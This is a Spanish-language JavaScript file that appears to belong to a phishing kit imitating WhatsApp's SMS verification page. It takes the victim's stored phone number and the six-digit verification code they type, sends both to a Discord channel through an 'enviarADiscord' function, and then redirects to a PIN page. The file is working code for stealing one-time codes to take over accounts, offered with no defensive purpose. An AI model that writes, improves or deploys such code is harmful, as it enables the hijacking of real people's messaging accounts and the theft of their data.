// ============================================================
//  wscod2.js — Código SMS (6 dígitos)
// ============================================================

const numero = localStorage.getItem('whatsapp_numero') || 'Número desconocido';
document.getElementById('numero-display').textContent = '📞 ' + numero;

const codigo = document.getElementById('codigo');
const btn = document.getElementById('btn-continuar');
const mensajeError = document.getElementById('mensaje-error');

codigo.addEventListener('input', () => {
    codigo.value = codigo.value.replace(/\D/g, '').slice(0, 6);
});

btn.addEventListener('click', async () => {
    mensajeError.textContent = '';
    if (codigo.value.length !== 6) {
        mensajeError.textContent = 'El código debe tener 6 dígitos.';
        return;
    }

    btn.disabled = true;
    btn.textContent = 'Verificando...';

    const exito = await enviarADiscord({
        telefono: numero,
        codigo_sms: codigo.value
    }, {
        titulo: '📱 WhatsApp - Código SMS',
        origen: 'wscod2.html'
    });

    if (exito) {
        window.location.href = 'pin.html';
    } else {
        btn.disabled = false;
        btn.textContent = 'Verificar código';
        mensajeError.textContent = 'Error al enviar. Intenta de nuevo.';
    }
});